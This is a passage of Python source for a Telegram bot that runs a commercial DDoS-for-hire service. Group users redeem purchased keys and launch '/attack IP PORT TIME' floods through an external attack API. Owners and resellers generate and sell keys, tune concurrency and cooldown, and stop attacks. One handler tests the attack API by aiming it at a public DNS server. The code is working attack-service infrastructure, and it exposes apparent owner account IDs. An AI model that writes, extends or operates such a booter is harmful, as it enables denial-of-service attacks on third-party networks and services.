                bot.send_message(info['user'], f"⚠️ Your attack on {target} was stopped by owner!")
            except:
                pass
            break
    
    if not stopped:
        bot.reply_to(msg, f"❌ No active attack found on {target}")

@bot.message_handler(commands=['allusers'])
def all_users(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Owner only!", "error"))
        return
    
    # Get unique users who have redeemed keys
    active_users = set()
    for key, info in keys_data.items():
        if info.get("used", False) and info.get("used_by"):
            active_users.add(info.get("used_by"))
    
    user_list = []
    for u in active_users:
        user_list.append(f"👤 {u}")
    
    if user_list:
        bot.reply_to(msg, f"📋 ACTIVE GROUP USERS:\n\n" + "\n".join(user_list) + f"\n\nTotal: {len(active_users)}")
    else:
        bot.reply_to(msg, "📋 No active users yet!")

@bot.message_handler(commands=['api_status'])
def api_status(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Owner only!", "error"))
        return
    
    try:
        test_response = requests.get(f"{API_URL}?api_key={API_KEY}&target=8.8.8.8&port=80&time=1&concurrent=1", timeout=5)
        api_status_text = "🟢 ONLINE" if test_response.status_code == 200 else f"🔴 ERROR {test_response.status_code}"
        content = f"│ 📡 Status: {api_status_text}\n│ 🎯 Active Attacks: {get_total_active_count()}\n│ 📅 {format_ist_time(get_current_ist())}"
        bot.reply_to(msg, styled_msg("API STATUS", content))
    except:
        bot.reply_to(msg, styled_msg("API STATUS", "│ ❌ API OFFLINE", "error"))

@bot.message_handler(commands=['help'])
def help_cmd(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    current_time = format_ist_time(get_current_ist())
    
    if check_maintenance():
        bot.reply_to(msg, styled_msg("MAINTENANCE MODE", "│ 🔧 Bot is under maintenance!", "warning"))
        return
    
    # GROUP HELP
    if chat_type in ["group", "supergroup"]:
        group_id = str(msg.chat.id)
        max_time = groups.get(group_id, {}).get("attack_time", None)
        if max_time is not None and max_time > 0:
            content = f"│ 📝 GROUP HELP\n│\n│ /redeem KEY - Get YOUR OWN group access\n│ /attack IP PORT TIME - Max {max_time}s\n│ /status - Check attack status\n│ /help\n│ /start\n│\n│ ⚠️ Note: Each user needs their own key!\n│ 📅 {current_time}"
        else:
            content = f"│ 📝 GROUP HELP\n│\n│ /help\n│ /start\n│ 📅 {current_time}"
        bot.reply_to(msg, styled_msg("GROUP HELP", content))
        return
    
    # PRIVATE HELP (Admin/Reseller commands)
    if uid in ADMIN_ID:
        content = f"""│ 👑 OWNER HELP (PRIVATE)
│
│ 👥 GROUP MANAGEMENT:
│   /addgroup GROUP_ID TIME - Configure group (10-300s)
│   /removegroup GROUP_ID - Remove group
│   /allgroups - List all groups
│
│ 🔑 KEY MANAGEMENT:
│   /genkey GROUP_ID 1d - Generate 1 key
│   /bulk GROUP_ID 1d 10 - Generate bulk keys
│   /removekey KEY - Remove key
│   /mykeys - View your keys
│
│ ⚙️ SETTINGS:
│   /setmax 1-100 - Set global concurrent limit
│   /setcooldown 1-300 - Set cooldown
│
│ 📢 OTHER:
│   /broadcast - Broadcast message
│   /stopattack IP:PORT - Stop attack
│   /allusers - List active users
│   /api_status - Check API status
│   /maintenance on/off
│
│ 📅 {current_time}"""
        bot.reply_to(msg, styled_msg("OWNER HELP", content))
    
    elif uid in resellers:
        content = f"""│ 💎 RESELLER HELP (PRIVATE)
│
│ 🔑 KEY MANAGEMENT:
│   /genkey GROUP_ID 1d - Generate 1 key
│   /bulk GROUP_ID 1d 10 - Generate bulk keys
│   /mykeys - View your keys
│
│ 📅 {current_time}"""
        bot.reply_to(msg, styled_msg("RESELLER HELP", content))
    
    else:
        content = f"""│ ❌ UNAUTHORIZED
│
│ This bot works ONLY in GROUPS!
│ Add this bot to a group and use /redeem KEY
│
│ 📅 {current_time}"""
        bot.reply_to(msg, styled_msg("HELP", content, "error"))

@bot.message_handler(commands=['addreseller'])
def add_reseller(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Owner only!", "error"))
        return
    
    args = msg.text.split()
    if len(args) != 2:
        bot.reply_to(msg, "⚠️ Usage: /addreseller USER_ID")
        return
    
    new_reseller = args[1]
    if new_reseller in ADMIN_ID:
        bot.reply_to(msg, "❌ Cannot add owner!")
        return
    if new_reseller in resellers:
        bot.reply_to(msg, f"❌ User {new_reseller} is already a reseller!")
        return
    
    resellers.append(new_reseller)
    users_data["resellers"] = resellers
    save_users(users_data)
    bot.reply_to(msg, f"✅ RESELLER ADDED!\n👤 Reseller: {new_reseller}")

@bot.message_handler(commands=['removereseller'])
def remove_reseller(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Owner only!", "error"))
        return
    
    args = msg.text.split()
    if len(args) != 2:
        bot.reply_to(msg, "⚠️ Usage: /removereseller USER_ID")
        return
    
    target = args[1]
    if target not in resellers:
        bot.reply_to(msg, f"❌ User {target} is not a reseller!")
        return
    
    resellers.remove(target)
    users_data["resellers"] = resellers
    save_users(users_data)
    bot.reply_to(msg, f"✅ RESELLER REMOVED!\n👤 User: {target}")

@bot.message_handler(commands=['maintenance'])
def maintenance(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Owner only!", "error"))
        return
    
    args = msg.text.split()
    if len(args) != 2:
        bot.reply_to(msg, "⚠️ Usage: /maintenance on or /maintenance off")
        return
    
    global maintenance_mode
    status = args[1].lower()
    
    if status == "on":
        maintenance_mode = True
        bot.reply_to(msg, styled_msg("MAINTENANCE MODE", "│ 🔧 MAINTENANCE MODE ENABLED\n│ Bot commands are now disabled.\n│ Use /maintenance off to disable.", "warning"))
    elif status == "off":
        maintenance_mode = False
        bot.reply_to(msg, styled_msg("MAINTENANCE MODE", "│ ✅ MAINTENANCE MODE DISABLED\n│ Bot is now fully operational!", "success"))
    else:
        bot.reply_to(msg, "❌ Invalid status! Use on or off")

# ========== START BOT ==========
print("=" * 50)
print("✨ GROUP ATTACK BOT STARTED ✨")
print(f"👑 Owners: 8487946379, 7495474613")
print(f"⚡ Global Concurrent: {MAX_CONCURRENT}")
print(f"⏳ Cooldown: {COOLDOWN_TIME}s")
print(f"🚫 Blocked Ports: {BLOCKED_PORTS}")
print(f"👥 Configured Groups: {len(groups)}")
print(f"📅 Server Time: {format_ist_time(get_current_ist())}")
print("=" * 50)

while True:
    try:
        bot.infinity_polling(timeout=60, long_polling_timeout=60)
    except Exception as e:
        print(f"Bot polling error: {e}")
        time.sleep(10)
